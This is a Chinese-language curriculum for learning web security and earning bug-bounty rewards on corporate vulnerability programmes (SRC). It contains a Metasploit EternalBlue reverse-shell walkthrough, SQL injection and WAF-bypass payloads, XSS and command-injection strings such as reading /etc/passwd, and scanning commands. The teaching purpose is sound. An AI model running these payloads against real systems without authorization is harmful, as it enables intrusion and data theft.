- 理解HTTP请求流程（对挖XSS、CSRF、越权至关重要）

**掘金相关知识点：**
```
知识点 → 能挖的漏洞
─────────────────────────────
HTTP请求/响应流程 → XSS、CSRF、越权
HTTP头部结构 → Host头注入、CRLF注入
Cookie/Session机制 → 会话固定、越权
SQL语法 → SQL注入（最主要掘金手段）
Linux命令 → 日志分析、后渗透
端口与服务 → 信息泄露（开放不必要的端口）
```

**现阶段可以做的掘金准备：**
1. 安装Burp Suite（抓包改包工具，掘金必备）
2. 学会看HTTP请求/响应头
3. 理解Cookie和Session的区别

### 学习资源
- 参考文件：`references/02_computer_basics.md`（详细命令与实验）

---

## 阶段3: Python编程

### 学习目标
掌握Python基础语法，能够编写爬虫和端口扫描脚本。

### 3.1 Python基础语法

**核心语法：**
```python
# 变量与数据类型
name = "Alice"
age = 25
skills = ["Python", "Linux", "Web安全"]

# 控制流
if port == 80:
    print("HTTP服务")
elif port == 443:
    print("HTTPS服务")
else:
    print("其他服务")

# 函数
def port_scan(target, port):
    # 端口扫描逻辑
    pass
```

### 3.2 爬虫编写

**Requests + BeautifulSoup 示例：**
```python
import requests
from bs4 import BeautifulSoup

url = "http://example.com"
response = requests.get(url)
soup = BeautifulSoup(response.text, 'html.parser')

# 提取所有链接
links = soup.find_all('a')
for link in links:
    print(link.get('href'))
```

**Scrapy框架基础：**
```python
import scrapy

class MySpider(scrapy.Spider):
    name = 'myspider'
    start_urls = ['http://example.com']

    def parse(self, response):
        yield {
            'title': response.css('h1::text').get(),
            'link': response.url
        }
```

### 3.3 端口扫描脚本

**Socket端口扫描器：**
```python
import socket
import threading
from queue import Queue

def port_scan(target, port):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((target, port))
        if result == 0:
            print(f"[+] 端口 {port} 开放")
        sock.close()
    except:
        pass

def scan_ports(target, start_port, end_port):
    for port in range(start_port, end_port + 1):
        t = threading.Thread(target=port_scan, args=(target, port))
        t.start()

# 使用
scan_ports("192.168.1.1", 1, 1024)
```

**使用Nmap库：**
```python
import nmap

nm = nmap.PortScanner()
nm.scan('192.168.1.0/24', '22-443')
for host in nm.all_hosts():
    print(f"主机: {host}, 状态: {nm[host].state()}")
```

### 🎯 实战掘金

**学完本章你可以编写自动化挖洞脚本，批量扫描目标！**

**掘金脚本方向：**

| 脚本类型 | 能挖的漏洞 | 预计产出 |
|---------|------------|------------|
| 子域名枚举脚本 | 发现更多攻击面 | 低危信息泄露 |
| 端口扫描脚本 | 发现开放的不必要服务 | 低危信息泄露 |
| 目录爆破脚本 | 发现后台/敏感路径 | 低危信息泄露 |
| SQL注入检测脚本 | 批量检测注入点 | 中危→高危 |
| XSS检测脚本 | 批量检测XSS点 | 低危→中危 |

**实战：编写你的第一个掘金脚本**
```python
# dir_bruteforce.py - 目录爆破（已包含在scripts/中）
# 用法：python dir_bruteforce.py https://target.com wordlist.txt

# 这个脚本可以帮你快速发现：
# - 后台登录页（/admin、/manager）
# - 敏感文件（/robots.txt、/sitemap.xml）
# - 备份文件（/backup、/db.sql）
# 这些都是低危漏洞，但累积起来也是收入！
```

**现阶段掘金行动：**
1. 用Python写一个子域名枚举脚本（发现SRC平台的边缘资产）
2. 用Python写一个目录爆破脚本（跑SRC目标的敏感路径）
3. 把发现的有价值路径整理成报告提交

> 💡 **掘金技巧**：很多SRC的高危漏洞，都是从「目录爆破发现敏感路径」开始的！

### ⚠️ 常见问题与排错

| 问题 | 原因 | 解决方案 |
|------|------|---------|
| `ModuleNotFoundError: No module named 'requests'` | 模块未安装 | `pip install requests` |
| `SyntaxError` 语法错误 | 缩进或括号不匹配 | 检查缩进（4个空格），检查括号闭合 |
| 脚本运行无结果 | 目标不可达或被防火墙拦截 | `ping target_ip` 测试连通性 |
| 端口扫描太慢 | 单线程 | 用多线程或Nmap库：`pip install python-nmap` |
| Python版本太旧 | 安装了Python 2.x | 重新安装Python 3.8+，确认 `python --version` |

**脚本调试技巧：**
```python
# 加打印语句定位问题
print(f"正在扫描: {target}:{port}")

# 用try-except捕获异常
try:
    response = requests.get(url, timeout=5)
except Exception as e:
    print(f"请求失败: {e}")
```

### 学习资源
- 参考文件：`references/03_python_practice.md`（完整代码示例）
- 脚本：`scripts/port_scanner.py`（端口扫描脚本模板）
- 脚本：`scripts/dir_bruteforce.py`（目录爆破脚本模板）
- 配套文件：`scripts/wordlist.txt`（目录爆破字典，开箱即用）
- 脚本：`scripts/xss_scanner.py`（XSS漏洞扫描器）
- 脚本：`scripts/sql_injection_tester.py`（SQL注入检测器）
- 脚本：`scripts/subdomain_enum.py`（子域名枚举器）
- 脚本：`scripts/check_env.py`（环境自检，运行前先检测）

---

## 阶段4: Kali Linux

### 学习目标
掌握Kali Linux安装配置，熟悉常用工具。

### 4.1 系统安装

**虚拟机安装（推荐）：**
- VMware Workstation / VirtualBox
- 分配资源：内存4GB+，硬盘50GB+，网络桥接/NAT
- 下载官方ISO：https://www.kali.org/get-kali/

**WSL2安装（Windows）：**
```bash
wsl --install -d Kali-Linux
```

### 4.2 环境配置

**基础配置：**
```bash
# 更新系统
sudo apt update && sudo apt full-upgrade -y

# 安装常用工具
sudo apt install -y vim net-tools nmap masscan gobuster

# 配置静态IP（根据需要）
sudo nano /etc/network/interfaces
```

**权限管理：**
```bash
# 添加普通用户
sudo adduser hacker
sudo usermod -aG sudo hacker

# 禁用root远程登录
sudo passwd -l root
```

### 4.3 常用工具分类

**信息收集：**
- Nmap：端口扫描
- Masscan：高速端口扫描
- theHarvester：邮箱/子域名收集
- Recon-ng：Web侦察框架

**漏洞扫描：**
- Nessus：商业漏洞扫描器
- OpenVAS：开源漏洞扫描
- Nikto：Web服务器扫描

**口令攻击：**
- Hydra：暴力破解
- John the Ripper：密码破解
- Hashcat：GPU加速破解

**无线攻击：**
- Aircrack-ng：WiFi破解套件
- Reaver：WPS破解

### 🎯 实战掘金

**学完本章你可以用工具自动化扫描，快速发现低危漏洞！**

**Kali工具 → 掘金对应表：**

| Kali工具 | 能挖的漏洞 | 奖金范围 |
|---------|------------|----------|
| Nmap + 脚本 | 开放不必要端口、服务漏洞 | 100-500元（低危） |
| Gobuster + 大字典 | 敏感目录/文件泄露 | 100-500元（低危） |
| Nikto | Web服务器配置错误 | 100-1000元（低危） |
| WhatWeb | 识别CMS版本（找已知漏洞） | 辅助工具 |
| Sublist3r | 子域名枚举（扩大攻击面） | 辅助工具 |

**实战：用Kali工具挖你的第一笔奖金**

```bash
# 步骤1：从SRC平台选一个目标（如：example.tencent.com）
# 步骤2：子域名枚举
sublist3r -d example.tencent.com -o subdomains.txt

# 步骤3：端口扫描发现服务
nmap -sV -p 1-65535 target.com

# 步骤4：目录爆破发现敏感路径
gobuster dir -u https://target.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

# 步骤5：把发现的有价值信息整理成报告提交
# 例如：发现 /backup/ 目录可访问 → 信息泄露（低危，100-500元）
```

> 💡 **掘金技巧**：很多新手的第一笔奖金就是从「信息泄露」开始的！用Nmap扫端口、用Gobuster跑目录，发现异常就报告。

**现阶段掘金行动：**
1. 安装Kali Linux（虚拟机或WSL2）
2. 学会用Nmap扫描SRC平台授权目标
3. 学会用Gobuster爆破Web目录
4. 提交第一个「信息泄露」低危漏洞

### ⚠️ 常见问题与排错

| 问题 | 原因 | 解决方案 |
|------|------|---------|
| Kali安装失败 | WSL未启用 | `wsl --install` 后重启电脑 |
| apt update报错 | 网络或源问题 | 换国内源：`sed -i 's/http.kali.org/mirrors.aliyun.com/g' /etc/apt/sources.list` |
| Nmap扫描被防火墙拦截 | 目标有防护 | 加参数绕过：`nmap -Pn -sS target.com` |
| Burp抓不到HTTPS | CA证书未安装 | 访问 http://burpsuite 下载CA证书并导入浏览器 |
| Metasploit启动慢 | 数据库未初始化 | `msfdb init` 初始化数据库 |
| 工具命令找不到 | 不在PATH中 | `which 工具名` 查找路径，或 `apt install 工具名` |

### 学习资源
- 参考文件：`references/04_kali_linux.md`（工具详解与实战）

---

## 阶段5: Metasploit

### 学习目标
掌握Metasploit框架使用，理解漏洞利用与后渗透。

### 5.1 MSF基础

**框架结构：**
```
modules/
├── exploits/      # 漏洞利用模块
├── payloads/     # 攻击载荷
├── auxiliary/     # 辅助模块
├── post/          # 后渗透模块
└── encoders/      # 编码模块
```

**基本命令：**
```bash
# 启动MSF
msfconsole

# 搜索模块
search ms17-010
search type:exploit platform:windows

# 使用模块
use exploit/windows/smb/ms17_010_eternalblue
show options
set RHOSTS 192.168.1.100
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.50
exploit
```

### 5.2 攻击载荷（Payload）

**常用Payload：**
- `windows/meterpreter/reverse_tcp`：反向TCP连接
- `windows/x64/meterpreter/bind_tcp`：正向TCP绑定
- `linux/x64/shell_reverse_tcp`：Linux反向Shell

**Meterpreter常用命令：**
```meterpreter
# 系统信息
sysinfo
getuid

# 文件操作
ls
cd
download /etc/passwd
upload backdoor.exe

# 进程迁移
ps
migrate PID

# 权限提升
getsystem
```

### 🎯 实战掘金

**学完本章你可以利用已知漏洞拿到Shell，挖掘高危漏洞！**

**Metasploit → 掘金对应：**

| MSF能力 | 掘金场景 | 奖金 |
|---------|------------|------|
| 搜索CVE模块 | 利用已知漏洞攻击SRC目标 | 高危5000-20000元 |
| 编写自定义Exploit | 0day漏洞利用（极难） | 严重50000+元 |
| 后渗透模块 | 证明漏洞危害（取证） | 提高漏洞评级 |

> ⚠️ **重要提醒**：Metasploit主要用于**授权渗透测试**和**靶场练习**。在SRC平台挖漏洞时：
> 1. 通常不需要真正弹Shell（证明漏洞存在即可）
> 2. 禁止在目标系统留后门
> 3. 禁止破坏目标系统数据

**SRC掘金中的正确做法：**
```
错误做法 ❌：
  用MSF弹Shell → 在目标服务器留后门 → 破坏系统 → 违法！

正确做法 ✅：
  用SQL注入读取数据 → 截图证明 → 提交报告 → 拿奖金！
```

**现阶段掘金行动：**
1. 在DVWA靶场练习使用SQLMap（比MSF更常用于SRC掘金）
2. 学会写POC（Proof of Concept）证明漏洞存在
3. 理解「证明危害」比「真正入侵」更重要

### 学习资源
- 参考文件：`references/05_metasploit.md`（完整实战案例）

---

## 阶段6: Web安全（OWASP Top 10）⭐ 掘金核心 ⭐

### 学习目标
掌握OWASP Top 10漏洞原理、利用方法与绕过技巧。**这是掘金最重要的阶段！**

### 6.1 SQL注入（SQL Injection）⭐ 掘金主力

**原理：**
用户输入未过滤直接拼接到SQL语句中。

**测试payload：**
```sql
# 联合查询
' UNION SELECT null, null, null--

# 布尔盲注
' AND 1=1--  (返回正常)
' AND 1=2--  (返回异常)

# 时间盲注
' AND sleep(5)--

# 报错注入
' AND extractvalue(1,concat(0x7e,version()))--
```

**绕过WAF技巧：**
- 内联注释：`/*!50000 SELECT */`
- 编码绕过：`%55NION` / `/**/SELECT`
- 大小写混淆：`UnIoN SeLeCt`
- 等价替换：`AND` → `&&`, `OR` → `||`

### 6.2 跨站脚本（XSS）

**反射型XSS：**
```html
<script>alert('XSS')</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
```

**存储型XSS：**
- 留言板注入
- 评论区注入

**DOM型XSS：**
```javascript
var name = location.hash.substring(1);
document.write("Welcome " + name);
```

### 6.3 越权访问（Broken Access Control）⭐ 掘金最容易

**原理：** 服务端未校验用户权限，导致可以操作其他用户的数据。

**测试payload：**
```
正常请求：
GET /api/user/info?user_id=1001

越权请求：
GET /api/user/info?user_id=1002  ← 查看其他用户数据
```

**掘金技巧：**
- 水平越权：用户A访问用户B的数据
- 垂直越权：普通用户执行管理员操作
- 这是**最容易挖到**的漏洞类型！

### 6.4 其他Top 10漏洞

**命令注入（Command Injection）：**
```bash
; ls
| cat /etc/passwd
& whoami
`id`
$(whoami)
```

**文件上传漏洞：**
- 前端JS绕过：禁用JS / Burp拦截修改
- MIME类型绕过：修改Content-Type
- 双扩展名：`shell.php.jpg`

**不安全反序列化：**
- PHP：`unserialize()`
- Java：Apache Commons Collections
- Python：Pickle

### 🎯🎯🎯 实战掘金（最重要！）

**学完本章你可以稳定挖到中高危漏洞，月入2000-8000元！**

**掘金优先级（按产出效率排序）：**

| 排名 | 漏洞类型 | 学会后能挖到 | 月收入预期 |
|------|------------|------------|--------------|
| 🥇 第1 | **越权访问** | 低危→中危（稳定） | 1000-3000元 |
| 🥈 第2 | **信息泄露** | 低危→中危（高频） | 1000-2000元 |
| 🥉 第3 | **SQL注入** | 中危→高危（高奖金） | 2000-8000元 |
| 4 | **逻辑漏洞** | 中危→严重（奖金最高） | 3000-15000元 |
| 5 | **XSS** | 低危→中危 | 500-1500元 |

**实战：挖你的第一笔越权漏洞**

```
目标：某SRC平台列出的授权目标
工具：Burp Suite（抓包改包）

步骤：
1. 注册两个测试账号（A和B）
2. 登录账号A，执行某个操作（如：修改个人信息）
3. 用Burp抓取请求包，找到标识用户ID的参数
4. 把用户ID改为账号B的ID，重放请求
5. 如果操作成功 → 越权漏洞存在！
6. 截图证明，写报告提交

预期奖金：低危200-500元，中危500-2000元
```

**实战：挖你的第一笔SQL注入**

```
目标：某SRC平台的Web应用
工具：SQLMap + Burp Suite

步骤：
1. 找到有数据库交互的页面（如：搜索框、登录框）
2. 在参数后加单引号测试：?id=1'
3. 如果页面报错 → 可能存在注入
4. 用SQLMap自动化利用：
   sqlmap -u "http://target.com/page?id=1" --dbs
5. 成功跑出数据库 → 高危漏洞！
6. 截图证明，写报告提交

预期奖金：中危1000-5000元，高危5000-20000元
```

> 💡 **掘金核心技巧**：
> 1. **越权漏洞**最好挖：注册两个账号，改ID参数试试
> 2. **SQL注入**奖金高：找到数据库交互点，用SQLMap跑
> 3. **信息泄露**最稳定：用目录爆破发现敏感文件
> 4. 提交报告时**配好截图**，审核通过率提高50%

**现阶段掘金行动（学完立即去做）：**
1. 注册腾讯TSRC，选一个授权目标
2. 用Burp抓包，测试越权漏洞（改ID参数）
3. 找到搜索框，测试SQL注入（加单引号）
4. 用目录爆破，寻找信息泄露
5. 把发现的漏洞写成报告提交

### ⚠️ 常见问题与排错

| 问题 | 原因 | 解决方案 |
|------|------|---------|
| SQL注入没反应 | 目标有WAF防护 | 尝试编码绕过：`union/**/select` 或 `%0b` 替换空格 |
| XSS payload没弹窗 | 被过滤了 | 尝试不同编码：`javascript:alert(1)`、`<img src=x onerror=alert(1)>` |
| 越权测试总被拦截 | 有权限校验中间件 | 尝试改Cookie中的token、或换不同角色的账号测试 |
| Burp抓不到包 | 代理配置错误 | 检查浏览器代理设置：127.0.0.1:8080，且Burp已启动 |
| 找不到注入点 | 测试面太窄 | 所有输入框、URL参数、Cookie、Header都要测 |

**Web安全排错流程：**
```
1. 确认目标可达 → ping / 浏览器直接访问
2. 确认Burp代理正常 → 访问 http://burpsuite 看是否拦截
3. 测试简单payload先 → 先测最基本的 `' OR '1'='1` 或 `<script>alert(1)</script>`
4. 逐步加复杂度 → 简单不行再试编码绕过、大小写混淆
5. 看响应差异 → 对比正常请求和注入请求的响应，找差异点
```

### 学习资源
- 参考文件：`references/06_web_security_top10.md`（详细漏洞原理与防御）

---

## 阶段7: 渗透测试流程

### 学习目标
掌握标准渗透测试流程：信息收集→漏洞验证→内网提权。

### 7.1 信息收集（Information Gathering）

**被动信息收集：**
```bash
# Whois查询
whois target.com

# DNS枚举
dig target.com ANY
nslookup target.com

# 子域名发现
sublist3r -d target.com
amass enum -d target.com
```

**主动信息收集：**
```bash
# 端口扫描
nmap -sS -p 1-65535 -T4 target.com
masscan -p1-65535 --rate=10000 target.com

# 服务识别
nmap -sV -sC target.com

# 目录扫描
gobuster dir -u http://target.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

### 7.2 漏洞验证（Vulnerability Verification）

**使用Nuclei自动化扫描：**
```bash
nuclei -u http://target.com -t cves/
nuclei -u http://target.com -t vulnerabilities/
```

**手工验证：**
- SQL注入：使用SQLMap
- XSS：手动插入payload测试
- 文件上传：尝试上传WebShell

### 🎯 实战掘金

**学完本章你可以系统化地挖漏洞，而不是碰运气！**

**渗透测试流程 = SRC掘金流程**

```
渗透测试流程               SRC掘金对应
─────────────────────────────────────────────
① 信息收集                  ① 子域名枚举 → 发现更多攻击面
    ↓                         （用Sublist3r、Amass）
② 漏洞扫描                  ② 用Nuclei/SQLMap批量检测
    ↓                     （自动化提高效率）
③ 手工验证                  ③ 确认漏洞是否真实存在
    ↓                     （避免误报，提高通过率）
④ 编写报告                  ④ 写SRC漏洞报告
    ↓                     （决定奖金多少！）
⑤ 交付结果                  ⑤ 提交到SRC平台
```

**实战：用渗透测试思维挖SRC漏洞**

```bash
# 第①步：信息收集（扩大攻击面）
sublist3r -d example.src.target.com -o subs.txt
# 发现了10个子域名 → 攻击面扩大10倍！

# 第②步：漏洞扫描（批量检测）
nuclei -l subs.txt -t vulnerabilities/ -o results.txt
# 自动检测出3个可疑漏洞

# 第③步：手工验证（确认危害）
# 用Burp手动验证Nuclei的扫描结果
# 确认其中2个是真实漏洞

# 第④⑤步：编写报告并提交
# 按SRC平台要求写报告
# 提交，等待审核通过拿奖金！
```

> 💡 **掘金技巧**：信息收集做得好，漏洞自动找上门。很多SRC赏金猎人花70%时间在信息收集上！

### 学习资源
- 参考文件：`references/07_penetration_test.md`（完整渗透测试案例）

---

## 阶段8: 靶场练手

### 学习目标
通过合法靶场巩固所学知识。

### 8.1 DVWA（Damn Vulnerable Web Application）

**安装：**
```bash
# Docker安装
docker run --rm -it -p 80:80 vulnerables/web-dvwa
```

**难度等级：**
- Low：无防护，直接注入
- Medium：简单过滤，容易绕过
- High：严格过滤，需要技巧
- Impossible：安全代码参考

**练习模块：**
- SQL Injection
- XSS (Reflected/Stored/DOM)
- CSRF
- File Inclusion
- File Upload
- Insecure CAPTCHA

### 8.2 Pikachu

**特点：**
- 中文界面，适合国内用户
- 涵盖常见Web漏洞
- 提供源码审计

### 8.3 Vulhub

**特点：**
- 真实漏洞环境
- 基于Docker Compose
- 涵盖Web、系统、中间件漏洞

### 🎯 实战掘金

**学完本章你可以在安全环境中练手，为SRC实战做准备！**

**靶场练习 = 掘金模拟训练**

| 靶场 | 练习的漏洞 | 对应SRC掘金场景 |
|------|------------|-------------------|
| DVWA SQL注入 | SQL注入Low→High | 挖SRC目标的SQL注入 |
| DVWA XSS | XSS过滤绕过 | 挖SRC目标的XSS |
| Pikachu 越权 | 越权漏洞练习 | 挖SRC目标的越权（最易！）|
| Vulhub Struts2 | RCE漏洞练习 | 挖SRC目标的RCE（奖金最高）|

**实战：在靶场练好后去SRC实战**

```
练习流程：
1. 在DVWA（Low级别）练习SQL注入 → 理解原理
2. 在DVWA（Medium级别）练习绕过过滤 → 学会绕过WAF
3. 在DVWA（High级别）练习高级绕过 → 挖掘真实漏洞
4. 去SRC平台找真实目标，应用所学技巧
5. 挖到漏洞 → 写报告 → 拿奖金！
```

> 💡 **掘金技巧**：先在靶场把漏洞类型练熟，再去SRC实战。这样提交的报告质量高，通过率也高！

**现阶段掘金行动：**
1. 搭建DVWA靶场（Docker一键部署）
2. 把每个漏洞模块都练到High级别
3. 去Pikachu练习越权漏洞（最容易挖的！）
4. 练好后，去SRC平台实战

### 学习资源
- 参考文件：`references/08_range_practice.md`（靶场搭建与通关指南）

---

## 阶段9: 护网攻防

### 学习目标
掌握护网行动中的攻防对抗技巧。

### 9.1 护网行动概述

**角色分工：**
- 攻击队（蓝军）：模拟黑客攻击
- 防守队（红军）：监测、防御、处置
- 裁判组：评分与裁决

### 9.2 应急响应

**Linux应急响应：**
```bash
# 检查异常进程
ps aux | grep -E "(curl|wget|bash|sh)"
netstat -tulnp | grep ESTABLISHED

# 检查异常文件
find /tmp -type f -name "*.sh" -mtime -1
```

### 🎯 实战掘金

**学完本章你可以理解防御者的思维，挖到更难发现的漏洞！**

**攻防思维 → 掘金应用：**

| 护网技能 | 掘金价值 |
|----------|----------|
| 了解防御手段 | 知道如何绕过WAF/IDS |
| 理解攻击溯源 | 学会清理痕迹（授权测试） |
| 掌握应急响应 | 理解漏洞的真实危害（写报告时用） |

> 💡 **掘金技巧**：理解防御者怎么防，才能更好地攻。很多高危漏洞都是因为理解了防御盲区才挖到的！

---

## 阶段10: CTF夺旗赛

### 学习目标
掌握CTF竞赛备赛思路、工具使用、真题解析。

### 10.1 CTF题型分类

**Web：**
- SQL注入、XSS、文件上传
- 序列化和反序列化
- SSRF、XXE

### 🎯 实战掘金

**学完本章你可以练手挖洞技巧，为SRC实战打基础！**

**CTF → 掘金对应关系：**

| CTF题型 | SRC漏洞类型 | 奖金 |
|---------|------------|------|
| Web SQL注入 | SQL注入 | 中危→高危 |
| Web XSS | XSS | 低危→中危 |
| Web 文件上传 | 文件上传漏洞 | 中危→高危 |
| Web SSRF | SSRF | 中危→高危 |
| 杂项 流量分析 | 信息泄露 | 低危 |

> 💡 **掘金技巧**：CTF题目都是真实漏洞的简化版。CTF练得好，挖SRC漏洞事半功倍！

**现阶段掘金行动：**
1. 注册BUUCTF平台，刷Web题型
2. 把CTF学到的技巧应用到SRC实战
3. 参加CTF比赛拿名次（简历加分，有助于求职）

---

## 阶段11: SRC漏洞挖掘 ⭐ 掘金实战核心 ⭐

### 学习目标
掌握教育漏洞、公益漏洞、企业SRC漏洞的挖掘与提交。**这是掘金专属章节！**

### 11.1 企业SRC（掘金主战场）

**知名SRC平台：**

| 平台 | 网址 | 奖金范围 | 结算速度 | 推荐指数 |
|------|------|----------|----------|------------|
| **腾讯TSRC** | security.tencent.com | 100-100000元 | 快 | ⭐⭐⭐⭐⭐ |
| **阿里ASRC** | asrc.alibaba.com | 200-50000元 | 中 | ⭐⭐⭐⭐ |
| **百度BSRC** | bsrc.baidu.com | 100-30000元 | 快 | ⭐⭐⭐⭐ |

**SRC挖掘技巧（实战经验）：**

```
技巧1：关注新上线业务
  → 新功能往往防护不完善，最容易出漏洞

技巧2：挖掘逻辑漏洞
  → 越权、支付绕过等逻辑问题，扫描器扫不出来，竞争小

技巧3：移动端APP抓包
  → PC端防护严密，但APP接口往往防护较弱

技巧4：子域名枚举发现边缘业务
  → 主站防护严密，但边缘系统（测试环境、旧系统）往往有漏洞

技巧5：关注GitHub信息泄露
  → 很多公司的代码/配置泄露在GitHub上
```

### 11.2 漏洞提交规范（决定奖金多少！）

**标准报告模板（直接复制用）：**

```
【漏洞标题】[站点名称] 越权漏洞（如：越权删除任意用户数据）

【漏洞URL】
https://example.com/api/user/delete

【漏洞描述】
在XXX功能模块，未对操作者的权限进行校验，导致普通用户可越权操作其他用户的数据。

【复现步骤】
1. 登录普通用户A，抓包记录正常请求
2. 修改请求中的user_id参数为其他用户的ID
3. 重放请求，发现操作成功，证明越权存在

【请求包截图】
[粘贴Burp截取的请求包]

【响应包截图】
[粘贴响应包，证明操作成功]

【危害证明】
可删除/修改任意用户数据，造成严重数据泄露和业务影响。

【修复建议】
1. 服务端对操作者身份进行严格校验
2. 使用服务端session，不依赖前端传参
3. 增加权限中间件，统一处理鉴权逻辑
```

> 💡 **提高奖金的技巧**：
> 1. 报告写得详细（+20%奖金）
> 2. 配好截图/POC（+30%通过率）
> 3. 说明危害严重性（+50%奖金评级）
> 4. 提供修复建议（+10%好感度）

### 🎯🎯🎯 实战掘金（最重要！）

**学完本章你可以稳定地在SRC平台掘金！**

**SRC掘金实战工作流（照着做）：**

```
第1步：选平台
  → 推荐新手选腾讯TSRC（结算快、规则清晰）

第2步：选目标
  → 从平台「资产列表」选一个看起来不太热门的目标
  → 新上线的业务最好挖！

第3步：信息收集
  → 子域名枚举：sublist3r -d target.com
  → 目录爆破：gobuster dir -u https://target.com -w wordlist.txt
  → 端口扫描：nmap -sV target.com

第4步：漏洞挖掘（按优先级）
  → 第1优先：测试越权（改ID参数）
  → 第2优先：测试信息泄露（敏感路径）
  → 第3优先：测试SQL注入（搜索框/登录框）
  → 第4优先：测试逻辑漏洞（支付/积分）

第5步：编写报告
  → 用上面的标准模板
  → 配好截图和POC
  → 说明危害严重性

第6步：提交等待
  → 通常1-3个工作日审核
  → 如果被拒，看拒绝理由，改进报告

第7步：奖金到账
  → 平台打款到支付宝/微信/银行卡
  → 开始挖下一个！
```

**新手第一个月掘金计划：**

| 周次 | 目标 | 预期产出 | 预期收入 |
|------|------|----------|------------|
| 第1周 | 学会用Burp，挖越权漏洞 | 2-3个低危 | 500-1000元 |
| 第2周 | 学会用SQLMap，挖SQL注入 | 1-2个中危 | 1000-3000元 |
| 第3周 | 学会目录爆破，挖信息泄露 | 3-5个低危 | 1000-2000元 |
| 第4周 | 综合应用，提高报告质量 | 稳定产出 | 累计3000-6000元 |

### ⚠️ 常见问题与排错

| 问题 | 原因 | 解决方案 |
|------|------|---------|
| 漏洞提交被驳回 | 报告写得太简单 | 按模板补全复现步骤+截图+危害证明 |
| 找不到漏洞 | 目标选得不好 | 换平台的新上线业务，或测试边缘系统 |
| 奖金比预期低 | 危害证明不足 | 补充具体数据泄露量/影响用户数 |
| 报告写了但没通过 | POC不够清楚 | 录屏+截图+请求响应包都附上 |
| 被平台警告 | 测试范围超出授权 | 只测试平台「资产列表」里的目标 |
| 一个月没挖到漏洞 | 方法不对或不够坚持 | 先从越权入手，每天至少测5个接口 |

**SRC掘金排错流程：**
```
1. 漏洞被驳回？
   → 看驳回原因 → 补充证据 → 重新提交

2. 找不到漏洞？
   → 换目标（新上线业务）→ 换漏洞类型（先测越权）→ 用APP接口测试

3. 奖金低？
   → 补充危害证明 → 说明影响范围 → 提高报告质量

4. 审核慢？
   → 选结算快的平台（腾讯TSRC）→ 避开节假日提交
```

### 学习资源
- 参考文件：`references/11_src_mining.md`（SRC挖掘实战）

---

## 阶段12: 内网渗透

### 学习目标
掌握内网提权、横向移动、痕迹清理。

### 🎯 实战掘金

**本章内容主要适用于授权渗透测试，SRC掘金中较少涉及。**

但学完本章可以：
- 理解漏洞的完整危害链（有助于提高漏洞评级）
- 在写报告时更好地说明漏洞严重性（→ 提高奖金）

> 💡 **SRC掘金提示**：内网渗透技能在SRC平台用得少（因为只测试外网资产），但在「渗透测试工程师」求职时是核心技能！

---

## 阶段13: 企业安全

### 学习目标
掌握等保测评、代码审计、数据安全技术。

### 🎯 实战掘金

**学完本章你可以：**
- 从防御者角度理解漏洞（有助于挖到更深层的漏洞）
- 求职「安全工程师」岗位（月入15K-40K）

**掘金 + 求职双轨发展：**
```
路径A：继续掘金（副业）
  → 熟练后月入8000-30000元
  → 适合作为副业，不影响主业

路径B：求职安全工程师（主业）
  → 初级：8K-15K
  → 中级：15K-25K
  → 高级：25K-40K
  → 专家：40K+
```

---

## 阶段14: 云安全

### 学习目标
掌握公有云、私有云、云原生攻防技术。

### 🎯 实战掘金

**学完本章你可以挖掘云配置错误导致的高危漏洞！**

**云安全 → 掘金对应：**

| 云漏洞类型 | 奖金 | 挖掘难度 |
|------------|------|----------|
| S3桶未授权访问 | 中危 1000-5000元 | ⭐⭐ |
| IAM配置错误 | 中危→高危 2000-10000元 | ⭐⭐⭐ |
| 元数据服务SSRF | 高危 5000-20000元 | ⭐⭐⭐⭐ |

> 💡 **掘金技巧**：云安全漏洞奖金高，但需要有云环境实战经验。建议先在有云业务的SRC平台练手。

---

## 阶段15: 面试就业

### 学习目标
掌握面试真题、简历优化、内推渠道。

### 15.1 面试真题

**常见面试题：**

**基础题：**
1. SQL注入如何防御？
   - 预编译（Prepared Statement）
   - 输入验证与过滤
   - 最小权限原则

2. XSS如何防御？
   - 输出编码（HTML实体编码）
   - CSP（Content Security Policy）
   - HttpOnly Cookie

### 15.2 简历优化

**项目经验描述示例（掘金经历怎么写进简历）：**

```
项目经验：
  SRC漏洞挖掘（副业/全职）
  2024.06 - 至今
  - 在腾讯TSRC、阿里ASRC等平台挖掘Web安全漏洞
  - 累计提交漏洞50+，通过率80%+
  - 擅长越权、SQL注入、信息泄露类漏洞挖掘
  - 累计获得奖金XX万元
```

> 💡 **求职技巧**：把SRC掘金经历写进简历，求职安全工程师时极具竞争力！

### 🎯 实战掘金

**学完本章你可以选择：继续掘金 vs 求职安全工程师**

**两种发展路径：**

```
路径A：掘金副业（推荐在校学生/在职人员）
  → 每天投入2-3小时
  → 月入2000-8000元
  → 不影响主业/学业

路径B：求职安全工程师（推荐应届毕业生/转行者）
  → 系统学习本技能全部15个阶段
  → 把SRC掘金经历写进简历
  → 月薪15K-40K（一线城市）
```

**薪资参考（2024）：**

| 级别 | 经验要求 | 月薪范围 | 对应掘金能力 |
|------|----------|----------|--------------|
| 初级安全工程师 | 0-2年 | 8K-15K | 能挖低危→中危漏洞 |
| 中级安全工程师 | 2-5年 | 15K-25K | 能稳定挖中危→高危漏洞 |
| 高级安全工程师 | 5-10年 | 25K-40K | 能挖严重漏洞 + 代码审计 |
| 安全专家/架构师 | 10年+ | 40K+ | 全面能力 + 团队管理 |

---

## 学习建议

### 时间规划

**零基础入门（6-12个月）：**
- 阶段1-3（法律+基础+Python）：2个月
- 阶段4-6（Kali+MSF+Web安全）：3个月 ⭐ 掘金核心
- 阶段7-8（渗透测试+靶场）：2个月
- 阶段9-12（护网+CTF+内网）：3个月
- 阶段13-15（企业+云+面试）：2个月

**快速掘金路线（有基础者）：**
- 直接学阶段6（Web安全）：2周 → 能挖中危漏洞
- 重点学阶段11（SRC挖掘）：1周 → 知道怎么提交
- 边学边挖：1个月 → 稳定产出

### 实践建议

1. **合法第一**：所有测试必须在授权范围内进行
2. **记录笔记**：使用Obsidian/Notion记录挖洞技巧
3. **搭建环境**：本地搭建DVWA、Pikachu等靶场练手
4. **参加比赛**：CTF、护网演练（简历加分）
5. **提交漏洞**：CNVD、SRC平台（**直接赚钱！**）

### 🎯 掘金行动清单（看完立即执行）

